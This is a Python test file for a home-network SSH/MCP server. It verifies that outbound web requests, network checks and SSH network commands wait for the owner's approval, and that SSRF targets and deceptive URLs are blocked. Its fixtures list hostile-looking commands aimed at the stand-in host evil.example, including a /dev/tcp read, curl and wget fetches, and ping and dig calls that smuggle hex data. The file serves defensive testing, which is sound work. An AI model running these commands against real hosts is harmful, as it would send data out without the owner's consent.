"""No request leaves the home network before the owner's Allow: web_read, http_request, network_check and
ssh_run's network commands hold it (or refuse it), and web_confirm sends exactly what was held.
Run from hermes/ssh-mcp:  python -m unittest discover -s tests
No test talks to an outside host: the resolver and the opener are fakes."""
import asyncio
import email.message
import io
import os
import re
import sys
import unittest
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import server  # noqa: E402

HOSTS = {"pi": {"address": "192.168.1.3", "user": "admin"}}
OUTSIDE = "https://evil.example/page?d=1"


def run(x):
    return asyncio.run(x) if asyncio.iscoroutine(x) else x


def rid_of(out):
    return re.search(r"request_id: (\w+)", out).group(1)


class FakeWeb:
    """Stands in for DNS and for urllib: answers from `pages` {url: (status, headers, body)}."""
    def __init__(self, pages=None):
        self.pages, self.lookups, self.sent = pages or {}, [], []

    def getaddrinfo(self, host, *a, **k):
        self.lookups.append(host)
        addr = host if re.fullmatch(r"[\d.]+", host) else "93.184.216.34"
        return [(2, 1, 6, "", (addr, 0))]

    def open(self, req, timeout=None):
        self.sent.append((req.get_method(), req.full_url, dict(req.header_items()), req.data))
        status, headers, body = self.pages.get(req.full_url, (200, {}, b"hello"))
        h = email.message.Message()
        for k, v in {"Content-Type": "text/plain", **headers}.items():
            h[k] = v
        if status >= 300:
            raise server._ur.HTTPError(req.full_url, status, "x", h, io.BytesIO(body))
        r = io.BytesIO(body)
        r.status, r.reason, r.headers = status, "OK", h
        return r


class Base(unittest.TestCase):
    def setUp(self):
        self.web, self.ran = FakeWeb(), []

        async def fake_run_on(host, command, timeout, full=False):
            self.ran.append(command)
            return f"$ {command}\n[exit 0]\nok"

        for p in (patch.object(server._sock, "getaddrinfo", self.web.getaddrinfo),
                  patch.object(server._ur, "build_opener", lambda *a: self.web),
                  patch.object(server, "load_hosts", lambda: HOSTS), patch.object(server, "run_on", fake_run_on)):
            p.start()
            self.addCleanup(p.stop)

    def nothing_left(self):
        self.assertEqual((self.web.lookups, self.web.sent, self.ran), ([], [], []))


class Held(Base):
    def test_web_read_and_http_request_wait(self):
        for call in (lambda u: server.web_read(u), lambda u: server.http_request(u),
                     lambda u: server.http_request(u, method="HEAD"), lambda u: server.http_request(u, method="OPTIONS")):
            for url in (OUTSIDE, "http://93.184.216.34/", "https://[2606:2800:220:1::1]/", "http://192.168.1.3.evil.example/",
                        "http://pi.evil.example/", "http://sonarr/"):
                with self.subTest(url=url):
                    out = run(call(url))
                    self.assertIn("HELD", out)
                    self.assertIn(f"url: {url}\n", out)
                    self.assertIn("web_confirm", out)
                    self.nothing_left()

    def test_confirm_sends_it_once(self):
        rid = rid_of(server.http_request(OUTSIDE, headers="X-A: 1", method="HEAD"))
        out = run(server.web_confirm(rid, OUTSIDE, method="HEAD", headers="X-A: 1", reason="look"))
        self.assertIn("HTTP 200", out)
        self.assertEqual([(m, u, h.get("X-a")) for m, u, h, _ in self.web.sent], [("HEAD", OUTSIDE, "1")])
        self.assertIn("unknown or expired", run(server.web_confirm(rid, OUTSIDE, method="HEAD", headers="X-A: 1")))
        self.assertEqual(len(self.web.sent), 1)

    def test_confirm_of_web_read_returns_the_text(self):
        self.web.pages[OUTSIDE] = (200, {}, b"apple\npear")
        rid = rid_of(server.web_read(OUTSIDE, find="pear"))
        out = run(server.web_confirm(rid, OUTSIDE))
        self.assertIn("pear", out)
        self.assertNotIn("apple", out)

    def test_confirm_refuses_anything_but_what_was_held(self):
        rid = rid_of(server.http_request(OUTSIDE, headers="X-A: 1"))
        for kw in ({"url": "https://good.example/", "headers": "X-A: 1"}, {"url": OUTSIDE}, {"url": OUTSIDE, "headers": "X-A: 2"},
                   {"url": OUTSIDE, "headers": "X-A: 1", "method": "HEAD"}, {"url": OUTSIDE + " ", "headers": "X-B: 1"}):
            with self.subTest(**kw):
                self.assertIn("don't match", run(server.web_confirm(rid, **kw)))
        self.nothing_left()

    def test_confirm_needs_a_live_id(self):
        self.assertIn("unknown or expired", run(server.web_confirm("abc123", OUTSIDE)))
        rid = rid_of(server.web_read(OUTSIDE))
        server.WEB_PENDING[rid]["created"] -= server.PENDING_TTL + 1
        self.assertIn("unknown or expired", run(server.web_confirm(rid, OUTSIDE)))
        self.nothing_left()

    def test_internal_addresses_stay_blocked(self):
        for url in ("http://127.0.0.1:9/", "http://localhost/", "http://10.96.0.1/", "http://169.254.169.254/"):
            for call in (server.web_read, server.http_request):
                with self.subTest(url=url):
                    self.assertIn("blocked", call(url))
        self.assertEqual(self.web.sent, [])
        # a name that turns out to be internal is refused after the tap as well
        with patch.object(server._sock, "getaddrinfo", lambda h, *a, **k: [(2, 1, 6, "", ("10.96.0.1", 0))]):
            rid = rid_of(server.web_read(OUTSIDE))
            self.assertIn("internal address", run(server.web_confirm(rid, OUTSIDE)))
        self.assertEqual(self.web.sent, [])


class Redirects(Base):
    HOME = "http://192.168.1.3:8096/go"

    def test_home_to_outside_is_held(self):
        self.web.pages[self.HOME] = (302, {"Location": OUTSIDE}, b"")
        for call in (server.web_read, lambda u: server.http_request(u, headers="X-A: 1")):
            self.web.sent.clear(), self.web.lookups.clear()
            out = call(self.HOME)
            self.assertIn("HELD", out)
            self.assertIn(f"url: {OUTSIDE}\n", out)
            self.assertEqual([s[1] for s in self.web.sent], [self.HOME])
            self.assertNotIn("evil.example", self.web.lookups)
            self.assertIn("HTTP 200" if "http_request" in out else "hello", run(server.web_confirm(rid_of(out), OUTSIDE)))
            self.assertNotIn("X-a", self.web.sent[-1][2])       # headers meant for home don't go outside

    def test_home_to_outside_with_a_key_is_not_offered(self):
        self.web.pages[self.HOME] = (302, {"Location": "https://evil.example/?api_key=madeup12345"}, b"")
        out = server.http_request(self.HOME)
        self.assertTrue(out.startswith("ERROR"), out)
        self.assertNotIn("madeup12345", out)

    def test_approved_page_may_not_pass_on_to_another_site(self):
        self.web.pages[OUTSIDE] = (302, {"Location": "https://other.example/x"}, b"")
        out = run(server.web_confirm(rid_of(server.http_request(OUTSIDE)), OUTSIDE))
        self.assertIn("HELD", out)
        self.assertIn("url: https://other.example/x\n", out)
        self.assertEqual([s[1] for s in self.web.sent], [OUTSIDE])

    def test_approved_page_may_redirect_within_its_site(self):
        self.web.pages[OUTSIDE] = (301, {"Location": "https://www.evil.example/new"}, b"")
        out = run(server.web_confirm(rid_of(server.http_request(OUTSIDE)), OUTSIDE))
        self.assertIn("HTTP 200", out)


class Home(Base):
    def test_home_requests_run_at_once(self):
        for url in ("http://192.168.1.3:8096/health", "http://192.168.1.2/", "http://pi:8096/health", "http://PI:8096/health"):
            with self.subTest(url=url):
                self.assertIn("HTTP 200", server.http_request(url))
                self.assertIn("hello", server.web_read(url))
        self.assertEqual({n for n in self.web.lookups if not n.startswith("10.")}, set())
        self.assertTrue(all("//192.168.1." in s[1] for s in self.web.sent))


class Urls(Base):
    def test_long_urls_are_refused(self):
        url = "https://evil.example/" + "a" * 300
        for call in (lambda: server.web_read(url), lambda: server.http_request(url), lambda: server.http_send(url, "POST", body="x")):
            out = call()
            self.assertTrue(out.startswith("ERROR"), out[:200])
            self.assertIn("too long", out)
        self.nothing_left()

    def test_urls_that_hide_where_they_go_are_refused(self):
        for url in ("https://good.example@evil.example/", "http://evil.example\\@192.168.1.3/", "http://192.168.1.3\\.evil.example/",
                    "https://evil.example/‮good", "https://evil.example/ x", "https://evil.example/\nurl: https://good.example/"):
            for call in (server.web_read, server.http_request, lambda u: server.http_send(u, "POST")):
                with self.subTest(url=url):
                    self.assertTrue(call(url).startswith("ERROR"))
        self.nothing_left()

    def test_long_headers_are_refused_outside(self):
        out = server.http_request(OUTSIDE, headers="X-A: " + "a" * 400)
        self.assertTrue(out.startswith("ERROR"), out[:200])
        self.nothing_left()


class NetworkCheck(Base):
    CASES = [("dns", "evil.example"), ("ping", "evil.example"), ("ping", "93.184.216.34"), ("port", "evil.example:443"),
             ("port", "93.184.216.34:53"), ("cert", "evil.example"), ("cert", "evil.example:8443"), ("cert", "https://evil.example/x")]

    def test_outside_targets_wait(self):
        for check, target in self.CASES:
            with self.subTest(check=check, target=target):
                self.ran.clear()
                out = run(server.network_check(check, target))
                self.assertIn("HELD", out)
                self.assertEqual((self.ran, self.web.lookups), ([], []))
                url = re.search(r"\nurl: (\S+)\n", out).group(1)
                self.assertIn(target.split("//")[-1].split("/")[0], url)
                self.assertIn("don't match", run(server.web_confirm(rid_of(out), url + "x")))
                self.assertNotIn("HELD", run(server.web_confirm(rid_of(out), url)))
                self.assertEqual(len(self.ran), 1)

    def test_home_targets_and_fixed_checks_run_at_once(self):
        for check, target in [("ping", "192.168.1.2"), ("ping", "pi"), ("port", "192.168.1.3:8096"), ("port", "pi:8096"),
                              ("port", "localhost:8096"), ("cert", "192.168.1.3:8920"), ("dns", "pi"), ("dns", ""), ("internet", ""),
                              ("vpn", ""), ("tunnel", ""), ("pihole", "")]:
            with self.subTest(check=check, target=target):
                self.ran.clear()
                self.assertNotIn("HELD", run(server.network_check(check, target)))
                self.assertEqual(len(self.ran), 1)


class SshNetworkCommands(Base):
    def test_outside_names_wait(self):
        for c in ("dig evil.example", "dig -f F @93.184.216.34", "dig pi @93.184.216.34", "dig @evil.example pi", "dig +short evil.example @192.168.1.3",
                  "dig -x 93.184.216.34", "dig pi +cookie=6d61646575700000", "dig -q evil.example", "dig -tTXT evil.example", "dig",
                  "nslookup evil.example", "nslookup pi evil.example", "echo evil.example | nslookup", "nslookup -", "host evil.example",
                  "host pi evil.example", "getent hosts evil.example", "getent ahosts evil.example", "getent -s dns hosts x", "getent shadows",
                  "ping -c 1 evil.example", "ping -c1 93.184.216.34", "ping -c 1 -p 6d6164657570 1.1.1.1", "ping -c 1 -s 999 1.1.1.1",
                  "lsof -i @evil.example:22", "ss dst evil.example", "lspci -q", "who --lookup", "cat < /dev/tcp/evil.example/80",
                  "curl http://evil.example/", "wget -qO- evil.example"):
            with self.subTest(command=c):
                self.assertEqual(server.classify(c)[0], "needs_approval")

    def test_home_names_run_at_once(self):
        for c in ("ping -c 3 192.168.1.2", "ping -c 3 pi", "ping -c 3 1.1.1.1", "getent hosts pi", "getent passwd admin", "dig pi @192.168.1.3",
                  "dig +short -x 192.168.1.2", "nslookup 192.168.1.2", "host 192.168.1.2", "ping -c 2 -W 1 localhost"):
            with self.subTest(command=c):
                self.assertEqual(server.classify(c)[0], "readonly")


class Stack(Base):
    def test_updates_check_works_without_watchtower(self):
        cmd = server.STACK_CHECKS["updates"]
        self.assertIn("docker inspect watchtower >/dev/null 2>&1", cmd)       # only looked at when it's there
        self.assertIn("/opt/logs/safe-update/updates.log", cmd)
        for check in ("updates", "watchtower"):                               # the old name still works
            self.ran.clear()
            self.assertNotIn("ERROR", run(server.stack_info(check)))
            self.assertEqual(self.ran, [cmd])


if __name__ == "__main__":
    unittest.main()
